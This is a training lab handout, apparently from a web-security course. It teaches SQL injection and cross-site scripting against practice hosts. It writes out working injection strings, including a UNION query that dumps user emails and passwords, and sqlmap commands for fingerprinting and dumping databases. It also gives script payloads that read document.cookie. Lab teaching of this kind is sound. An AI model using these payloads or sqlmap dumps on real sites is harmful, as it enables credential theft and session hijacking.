## **LAB ACCESS GUIDELINES**

To support the completion of this scenario, you are provided with a Kali VM.

Browser-based access is provided via the web service for GUI.

|   |   |   |   |
|---|---|---|---|
|**VM**|**IP**|**Username**|**Password**|
|Kali|192.168.125.120|kali|hacker|

For VPN access steps see the Rules section.

The ethical ninja website is running at `www.ethical.ninja` on IP `192.168.125.20`. Don't forget to update your hosts file to access it properly.

```
echo "192.168.125.20 www.ethical.ninja" | sudo tee -a /etc/hosts
```

## **SQL INJECTION**

SQL Injection is one of the most common and severe web application Injection attacks that you might come across today. Along with other type of injection attacks it makes up for the 1st most found vulnerability in applications.

SQL Injection is an injection attack that affects the construction of Structured Query Language statements used to communicate with Relational Database Management Systems (RDBMS) or commonly referred to as database systems.

### The SQL Language

SQL is an ISO standard for database queries and is widely used across many database applications. It's a text based query language that is transmitted over a TCP/IP connection with a client application.  
  

An RDBMS is consisted of the following elements:

```
Element	  Description
Database  A self contained database which holds information in a structured form called ?tables?
Table	  A pre-defined record container which defines the attributes/fields of a record as well as indexes used for speedy lookup
Column	  A record field which has a pre-defined type (integer, string, boolean, timestamp, etc) and attributes (indexed column, non-
          null column, etc)
Row	  A row is an actual record containing values for columns. An example of a row can be the information of a user such as 
          username, email, password, etc
```

Consider the following table as shown in the slides and populated with the following records/rows.

```
user_id	name	last_name   login	password   is_active
1	John	Snow	    Jsnow	12345	   1
2	Adam	Smith	    Asmith	Letmein	   1
3	Daniel	Lewis	    dlewis	secret	   0
```

Using the SQL language we can query this table in a natural language form. There are a number of keyword commands that we can use to do that. A common query structure would look like this:

```
Command	  Columns	  Records Source	Conditional Clause
SELECT	  user_id, name	  FROM users	         WHERE user_id = 1
```

It is worth noting that different commands have different statement structures and that commands can be combined together to form complex queries. For the purposes of this course we won't go into too many details about such queries.  
  

The most common commands are:

```
Command	Description	                                Example
SELECT	Retrieve records from a table or directly	SELECT * FROM users
UPDATE	Change record fields	                        UPDATE users SET password = 'newpassword' WHERE user_id = 1
DELETE	Delete/remove records from table	        DELETE FROM users WHERE user_id = 1
INSERT	Insert records into a table	                INSERT INTO users (name, last_name) VALUES ('Jack', 'Daniels')
```

### SQL Operators

SQL Operators are key-words or characters with special meaning. They can be used to filter specific information from record requests as well as combine multiple requests or table records together.

The most basic operators are the ones used in WHERE statement that filter for specific conditions that need to exist in record columns.

The following operators exist for such statements:

```
Operator	Description	                 Example
=	        Value equal to another value	 SELECT * FROM users WHERE user_id = 1
<	        Value is less than	         SELECT * FROM users WHERE LEN(name) < 5
<=	        Value is less or equal than	 SELECT * FROM users WHERE LEN(name) ? 10
>	        Value is greater than	         SELECT * FROM users WHERE LEN(name) > 5
>=	        Value is greater or equal than	 SELECT * FROM users WHERE LEN(name) >= 5
```

There are also boolean operators that can join together multiple requests or can satisfy a parameter given a boolean operation.

```
Operator	Shortcut	Description	                     Example
AND	        &&	        Logical and (one AND the other)	     SELECT * FROM users WHERE user_id = 1 AND is_active = 1
OR	        ||	        Logical or (one OR the other)	     SELECT * FROM users WHERE name = 'John' OR name = 'john'
XOR	        ^	        Logical XOR (one XOR the other)1     SELECT * FROM users WHERE name LIKE '%J%' XOR is_active=1
NOT	        !	        Logical NOT (NOT one)	             SELECT * FROM users WHERE is_active NOT is_active
```

Combination operators can combine multiple tables or statements together. These operators can be used in SQL Injection attacks to retrieve data from tables

```
Operator	  Description	                                               Example
UNION	          Append the results of a new statement to the original        SELECT name FROM users UNION SELECT name from users2
                  statement results	
INNER/LEFT/       Join additional columns from other tables into the results   SELECT name, email FROM users INNER JOIN emails on 
RIGHT/FULL JOIN                                                                users.user_id = emails.user_id
		
```

### SQL Comments

The most important type of operators in SQL Injection attacks are the comment operators. These special operators allow attackers to comment out any characters/statements that are placed after the injection location, making it easier to construct statements that are valid and can be executed.

The SQL standard defines a number of comment operators that are widely implemented in most technologies. Those are:  
  

```
Operator     Description	                                            Example
#	     Line comment. Anything after this is a comment until the       SELECT 1 # comment
             next new line feed	
--	     Line comment. Same as above (note that some databases          SELECT 1 -- comment
             require a space after the comment characters	
/* */	     Multi-line comment. Anything in between the two                SELECT /* comment */ 1
             comment characters is a comment	
```

### Injecting SQL

Like mentioned before, SQL injection attacks attempt to modify statements prepared by the application before they are transmitted to the database server. This can be achieved by surgically supplying parameters, that are not properly filtered, into requests that communicate with the database.

Consider the database of an application with the following tables:

users

```
user_id	 email	                name	password
1	 jack@website.com	Jack	s3cret
2	 paul@website.com	Paul	password
3	 admin@website.com	admin	123456
```

products

```
product_id	product_name	 product_description
1	        32GB USB Stick	 A stick to stick anywhere
2	        Mouse	         A mouse that runs around on it's own
3	        USB Keyboard	 A keyboard with fancy lights to confuse you
```

Consider that the following SQL parameter is fed into the database as part of a product search functionality:

```
SELECT product_id, product_name, product_description FROM products WHERE product_name LIKE '%parameter%'
```

If the parameter value is supplied by the user (excluding the percentage wildcard character %) and is not properly filtered then an attacker can change the schematics of the statement into something malicious.  
  

The most straight forward attack type we can do in this statement is to force the application to return all products. We can do that by forcing the WHERE operator to evaluate always to true.  
  

The first step would be to escape from the string quotes inserted by the application. We can easily do that by adding the quote character in our parameter. This will create the following invalid statement:

```
SELECT product_id, product_name, product_description FROM products WHERE product_name LIKE '%'%'
```

To make this statement valid we can use comments to phase out the rest of operators/characters. We can use a line comment such as ? -- ? (note the spaces)  
  

The resulting request will look like this:

```
SELECT product_id, product_name, product_description FROM products WHERE product_name LIKE '%' -- %'
```

(Note that this statement will also result in the application returning all products, but for the sake of the exercise let's ignore that)

The next step is to force the WHERE operator to always evaluate to TRUE (and therefore include all records). To do that we can use the OR operator in a sense of ?something OR true? which will always return true. Let's use OR 1

```
SELECT product_id, product_name, product_description FROM products WHERE product_name LIKE '%' OR 1 -- %'
```

This will return the desired number of results. We have successfully affected the schematics of the statement by injecting the following string as a parameter:

```
' OR 1 --
```

In the previous example, we've seen how we can modify the schematics of a statement and force it to always evaluate to true. However, the resulting records are of no use to us. Our ultimate goal is to access records that are considered to be sensitive and secret, such as user credentials. If we know that user's are stored in the ?users? table and the name of their columns (email, password) then we can use the UNION operator to append records in the resulting response.

To do that we need to consider the following:

- Know the name of the table and columns that we are after
    
- Know the number of columns requested by the original statement (otherwise it will fail)
    
- Know the types of the originally selected columns of the statement
    
- Know which columns are printed on the page and therefore used to print out data
    

The reason why we need to identify the column types is because some database servers or database drivers will refuse to cast different type columns. It is worth noting the string type columns would accept any other types as long as they can be cast-ed into a string.  
  

To identify the number of columns and their types we use the NULL value (which casts into anything) and do the following:

1. Find the number of columns by adding one NULL variable at a time until there is no error in the statement
    
2. Try different types in each of the columns until there is no error in the statement
    

Remember, the UNION operand can be used as follows:

```
SELECT col1,col2,col3 FROM mytable UNION SELECT other1, other2, other3 FROM othertable
```

The above example would read the contents of othertable table and append them to the resulting records set under the col1, col2, col3 columns.  
  

For the original example, assuming that we did not know the number of columns we'd do the following steps:

```
#	Injected Parameter	            Result
1	' UNION SELECT NULL --              ERROR
2	' UNION SELECT NULL,NULL --         ERROR
3	' UNION SELECT NULL,NULL,NULL --    SUCCESS
```

With this, we've identified that there are 3 columns available for us to extract data into. The next step is to identify the type. We do that with the following injections:

```
#	Injected Parameter	            Result	Remarks
1	UNION SELECT "test",NULL,NULL --    ERROR	A non-string column
2	UNION SELECT NULL,"test",NULL --    SUCCESS	A column that can cast strings
3	UNION SELECT NULL,NULL,"test" --    SUCCESS	Same as above
4	UNION SELECT 0,NULL,NULL --         SUCCESS	A potential integer column
5	UNION SELECT NULL,0,NULL --         SUCCESS	A potential integer or string column
6	UNION SELECT NULL,NULL,0 --         SUCCESS	Same as above
```

With the above we've determined that the second and third columns can be used to retrieve any number of items. We can then prepare our injection attack as follows:  
  

```
' UNION SELECT NULL, email, password FROM users -- 
```

This will result to the following statement which would print the email and password for every user in the users table

```
SELECT product_id, product_name, product_description FROM products WHERE product_name LIKE '%' UNION SELECT NULL, email, password FROM users -- %'
```

### SQLMAP

sqlmap is an open source penetration testing tool that automates the process of detecting and exploiting SQL injection flaws and taking over of back-end database servers.

In this lab we are going to use sqlmap to perform sql injection attacks on some target applications. Test that sqlmap is accessible by a terminal by executing the following command:  
  

```
root@kali:~# sqlmap 
```

Sqlmap comes with a large number of options. You can view them by using the -hh option as shown below  
  

```
Usage: python3 sqlmap [options]
Options:
  -h, --help            Show basic help message and exit
  -hh                   Show advanced help message and exit
  --version             Show program's version number and exit
  -v VERBOSE            Verbosity level: 0-6 (default 1)
  Target:
    At least one of these options has to be provided to define the
    target(s)
    -u URL, --url=URL   Target URL (e.g. "http://www.site.com/vuln.php?id=1")
    -d DIRECT           Connection string for direct database connection
    -l LOGFILE          Parse target(s) from Burp or WebScarab proxy log file
    -m BULKFILE         Scan multiple targets given in a textual file
    -r REQUESTFILE      Load HTTP request from a file
    -g GOOGLEDORK       Process Google dork results as target URLs
    -c CONFIGFILE       Load options from a configuration INI file
  Request:
    These options can be used to specify how to connect to the target URL
    -A AGENT, --user..  HTTP User-Agent header value
    -H HEADER, --hea..  Extra header (e.g. "X-Forwarded-For: 127.0.0.1")
    --method=METHOD     Force usage of given HTTP method (e.g. PUT)
    --data=DATA         Data string to be sent through POST (e.g. "id=1")
    --param-del=PARA..  Character used for splitting parameter values (e.g. &)
    --cookie=COOKIE     HTTP Cookie header value (e.g. "PHPSESSID=a8d127e..")
    --cookie-del=COO..  Character used for splitting cookie values (e.g. ;)
    --load-cookies=L..  File containing cookies in Netscape/wget format
    --drop-set-cookie   Ignore Set-Cookie header from response
    --mobile            Imitate smartphone through HTTP User-Agent header
...
```

### Injecting GET parameters

SQL injection attacks can be carried out on GET and POST parameters, cookie header values and more. In this scenario we are going to test SQL injection on GET parameters. If we browse the www.ethical.ninja website and navigate to the vulnerable Forex Rates page and select a currency we would have the URI which contains the parameter **c** which we've identified as vulnerable to SQL injection attacks.

```
url: http://www.ethical.ninja/forex-rates/?c=USD
```

We can now try to use sqlmap to see if the ?c? parameter is injectable and if so use sqlmap to exploit the SQL injection vulnerability. In order to do that we have to copy/paste the URL in our browser (the one containing the parameter) and pass it to sqlmap using the -u command line flag, which specifies the target URL as shown below:

> If the URL you are assessing requires authenticated access then you can provide the cookie variable given by the server using the following command line flag:  
>   
> 
> ```
> --cookie='<your complete cookie header>'
> ```
> 
> You may find the cookie variable using the developer tools in your web browser under the network tab.

```
root@kali:~# sqlmap -u "http://www.ethical.ninja/forex-rates/?c=USD"
```

After running the above command, you will see that sqlmap has identified the back end database as a MySQL server and has identified an injection point which could be exploited using three types of SQL injection attacks:

- Boolean based Blind SQL Injection: An if/then/else type of injection where information is extracted by evaluating and brute-forcing queries about contents of the database.
    
- time-based Blind SQL Injection: Similar as the above but use of time-based queries instead of if/then/else ones.
    

Once sqlmap is executed for a target domain it stores information under the .sqlmap directory of the current user. Any steps that you do (eg extracting contents of the database) or any vulnerable parameters that are found are stored within that directory. This provides persistence over multiple executions of sqlmap. If a vulnerability is found for a target URL then sqlmap will not re-test it but rather use the information stored inside that folder.

### Exploiting the Vulnerability

Now that have identified a vulnerable parameter we can use sqlmap to exploit the SQL injection vulnerability. As we said, sqlmap has MANY options. However, there is a smaller set of options we can use to perform the exploitation, summarised below:  
  

```
Fingerprint:
    -f, --fingerprint   Perform an extensive DBMS version fingerprint
  Enumeration:
    These options can be used to enumerate the back-end database
    management system information, structure and data contained in the
    tables. Moreover you can run your own SQL statements
    -a, --all           Retrieve everything
    -b, --banner        Retrieve DBMS banner
    --current-user      Retrieve DBMS current user
    --current-db        Retrieve DBMS current database
    --hostname          Retrieve DBMS server hostname
    --is-dba            Detect if the DBMS current user is DBA
    --users             Enumerate DBMS users
    --passwords         Enumerate DBMS users password hashes
    --privileges        Enumerate DBMS users privileges
    --roles             Enumerate DBMS users roles
    --dbs               Enumerate DBMS databases
    --tables            Enumerate DBMS database tables
    --columns           Enumerate DBMS database table columns
    --schema            Enumerate DBMS schema
    --count             Retrieve number of entries for table(s)
    --dump              Dump DBMS database table entries
    --dump-all          Dump all DBMS databases tables entries
    --search            Search column(s), table(s) and/or database name(s)
    --comments          Retrieve DBMS comments
    -D DB               DBMS database to enumerate
    -T TBL              DBMS database table(s) to enumerate
    -C COL              DBMS database table column(s) to enumerate
    -X EXCLUDECOL       DBMS database table column(s) to not enumerate
    -U USER             DBMS user to enumerate
    --exclude-sysdbs    Exclude DBMS system databases when enumerating tables
    --where=DUMPWHERE   Use WHERE condition while table dumping
    --start=LIMITSTART  First query output entry to retrieve
    --stop=LIMITSTOP    Last query output entry to retrieve
    --first=FIRSTCHAR   First query output word character to retrieve
    --last=LASTCHAR     Last query output word character to retrieve
    --sql-query=QUERY   SQL statement to be executed
    --sql-shell         Prompt for an interactive SQL shell
    --sql-file=SQLFILE  Execute SQL statements from given file(s)
```

It is very easy to use these options. Simply edit the command line we used earlier and append the desired option. The example below shows how to perform an extensive fingerprint of the remote DBMS, including the underlying operating system.  
  

```
root@kali:~# sqlmap -u "http://www.ethical.ninja/forex-rates/?c=USD" -f
```

### Injecting POST parameters

Being able to inject and exploit GET parameters is great but there are a LOT of SQL injection vulnerabilities based on the injection of POST parameters. In this lab we are going to use sqlmap to identify and exploit those types of vulnerabilities.

For this lab we are going to target the same URL only this time the c parameter will be passed through a POST request. The back end web application allows parameters to be passed either through GET or POST.

When given the choice it is always a better option to use POST since request variables are not logged by the default web server logging mechanism.

In order to identify the POST parameters passed to an application, one could simply view the source code of the application and identify them, make use of the developer tools offered by the browser or even use a web application testing proxy such as ZAP or Burp. In our example none of these options would work since the application does not explicitly makes use of POST requests for the c parameter. It can be identified by manually sending a POST request with that variable set. Some programming frameworks would accept both types of requests.  
  

Try typing anything inside both fields and press enter. Nothing will appear in the URL as the data typed will be sent to the server using the POST method. We can use sqlmap to test both fields but first we need to know the fields name to test. In order to do that let's press CTRL+U to view the source code of the above page and find out the parameters used.  
  

Now we are ready to use sqlmap to exploit this vulnerability. To specify POST parameters we simply make use of the ?data flag to specify the data to be POSTed to the web server. Simply execute the following command and pass the necessary parameters to begin testing for SQL injection vulnerabilities (use the default options when asked for user input)  
  

```
root@kali:~# sqlmap -u "http://www.ethical.ninja/forex-rates/" --data "c=USD"
```

> Note that if more than two parameters must be specified in a POST request you may join them using the ampersand character as shown below:  
>   
> 
> ```
> --data="param1=value1&param2=value2"
> ```

### Exploiting the Vulnerability

Like before we can exploit the new found vulnerability by adding the desired option at the end of the command line. Try to answer the questions.

## **CROSS SITE SCRIPTING (XSS)**

Similarly to the SQL injection vulnerability, we will explore and analyse XSS vulnerabilities then apply what we learn to the Ethical Ninja website.

Cross Site Scripting (XSS) attacks are types of attacks that make use of client-side scripts such as Javascript to insert our own content into someone else's web page.

This is achieved by locating a way to affect the resulting HTML document through requests that contain unexpected items that result into modifying the document. XSS attacks are caused by the failure of the web application to appropriately filter special HTML elements when constructing a document using user submitted variables.

We can perform such type of attacks by identifying unfiltered GET, POST or header parameters that end up in the document. The quickest way to assess that is to identify the location of our controlled parameter within the actual HTML code and attempt to escape or construct HTML entities.

A very common scenario with XSS attacks and one of the most important attack vectors that affect web applications is the ability of attackers to read the cookie of whoever triggers this vulnerability and transmit it to a remote server. This would result into exposure of session information and could allow attackers to hijack the session of a user.

Cross Site Scripting attacks can be divided into two main categories according to the payload delivery

### Reflective  
  

Reflective XSS attacks are the ones where the payload needs to be send along side the request in order to trigger the vulnerability. This means that whatever the request is, it must contain one or more parameters that would affect the construction of the HTML document. Usually, these parameters come in the form of GET request parameters. However, it is possible to also submit parameters through POST requests and as part of a header by tricking a client to visit an attacker-controlled website. This can be achieved through client side scripting or by creating and auto-submitting a fraudulent form.

> Access the SilensecVulnApp machine (192.168.125.100) and navigate to the website hosted by this machine. Head to the Reflective XSS 1 page located under the Cross Site Scripting menu.  
>   
> Execute a few search queries to familiarise yourself with the search feature.

In order to test for XSS attacks, we need to identify a location where the developer of this web application has failed to properly sanitise user controlled parameters. In our case, the user controlled parameter is the search element that you've just typed in the search feature.

A nice and quick way to test for XSS attacks is to submit the following string (given by OWASP XSS Filter Evasion Cheatsheet) in user controlled parameters:

```
'';!--"<XSS>=&{()}
```

The above string would test special character filtering and would identify whether or not the appropriate steps were taken by the programmer to ensure that filtering takes place. Before we submit this payload we first need to identify the locations where user controlled parameters appear within the response document.  
  

> - Do a search by specifying a uniquely recognisable string to the search feature such as 'XXXXXXX'.
>     
> - View the response page source code by either doing a 'Right Click > View Source' or hitting the 'CTRL+U' key keyboard combination in your browser.
>     
> - Do a string search ('CTRL+F') for the string you've just typed in the search feature
>     

The resulting document would have your parameter placed at the several locations.  
  

Now, there are two potential locations that we need to test:

```
#  Situation	                       Goal	                              Test With
1  Our parameter is enclosed in        To escape from the quoted              We can test escape with the quote " character
   double quote characters (")	       value and affect the input element
2  Our parameter is within an          To check whether we can 	              We can test if <element> tags are encoded
   h4 element	                       inject other elements
```

For the attack to be successful, the application must fail to sanitise the input parameter we just provided before printing it in the resulting document. The easiest way to test this is to try entering some HTML into the search box and see if it is displayed back. This is where the OWASP XSS test string comes into play. It contains most of the characters needed to test whether or not each part of the document printed parameter is filtered.  
  

> - Re-submit the search form with the search parameter equal to the OWASP XSS test from above (You may also prepend a search-able string to the payload as such:
>     
> - XXXXXX'';!--"<XSS>=&{()}
>     
> - Open the source code of the resulting document and navigate to the location where your parameter is printed
>     

Looking at the source code, the first appearance of our string (inside the input element) is filtered since the quote character (") is replaced with the &quot; element. However, in the second location the application fails to appropriately encode the less than (<) and greater than (>) characters allowing us to construct a new object (which in this case is the <XSS> object which means nothing).  
  

Now, in order to exploit this vulnerability we need to construct a payload string which would result into tricking a browser to execute code. In our case, where we can construct new HTML elements, we will inject a new <script> element which would allow us to execute Javascript code (this is the default behaviour of the <script> element). Therefore, if we wanted to pop up a message to the user we would send the following parameter:

```
<script>alert(0)</script>
```

Client side scripts may also access the Cookie header variables (the ones used to identify the user session) via the document.cookie object field. In our case, the website does not create any cookies, however if you wanted to access your current cookie contents you would execute the following command:

```
  <script>alert(document.cookie);</script>
```

Now, if you have a look at the browser URL address, you would see that the injected parameter is passed through the URI. If we copy that and give it to someone else, then their browser will execute the javascript code you've set as the payload.  
  

> - Navigate to the Reflective XSS 2 page under the Cross Site Scripting menu.
>     
> - Identify the injection point using the same technique shown above
>     
> - Inject the alert(1) payload at the injected location (Hint: Have a look at the onfocus and autofocus attributes of input elements)
>     

### Stored

With stored XSS, we work under the same principle as in Reflected. The difference between the two is that the target site would store your attack parameter and display it to all users accessing the site. The implications of Stored XSS attacks are far more critical than Reflective.

The target system we are trying to inject code at is a simple commenting system where users are free to leave their comments which would in turn be visible to any user visiting this page. Our next step is to probe the available parameters for posting a message in order to identify potential injection points.  
  

> - Navigate to the Stored XSS page under the Cross Site Scripting menu.
>     
> - Familiarise yourself with the functionality offered in this page
>     

  
  
The target system we are trying to inject code at is a simple commenting system where users are free to leave their comments which would in turn be visible to any user visiting this page. Our next step is to probe the available parameters for posting a message in order to identify potential injection points.  
  

> - Using the OWASP injection string or by carefully analysing the HTML document, identify the injection points
>     
> - Identify the technique that we need to use in order to inject code
>     
> - Inject the following javascript payload into the document: alert(0)
>     

Once you are complete, visit this page using a different browser (or using private browsing in your current browser). You should be able to see the javascript message we just injected without having to visit a special URL given to you by an attacker.  
  

### Challenge

Perform XSS on the Ethical Ninja website.  
  

> - Navigate to the Forex Rates page and click on a currency
>     
> - Identify the injection points of the c GET parameter
>     
> - Exploit the vulnerability by injecting the following javascript code
>     
> 
> ```
> alert(document.cookie)
> ```
> 
> - Copy the Injected URL and open a new browser (or switch to private browsing)
>     
> - Log into the Internet banking system by clicking on iNBank Login then Personal Banking. Use demo account with username demo and password password to log in
>     
> - Paste the URL that contains the javascript payload into the currently logged in browser session. What do you see?
>     

###   
  
Finally

Answer questions provided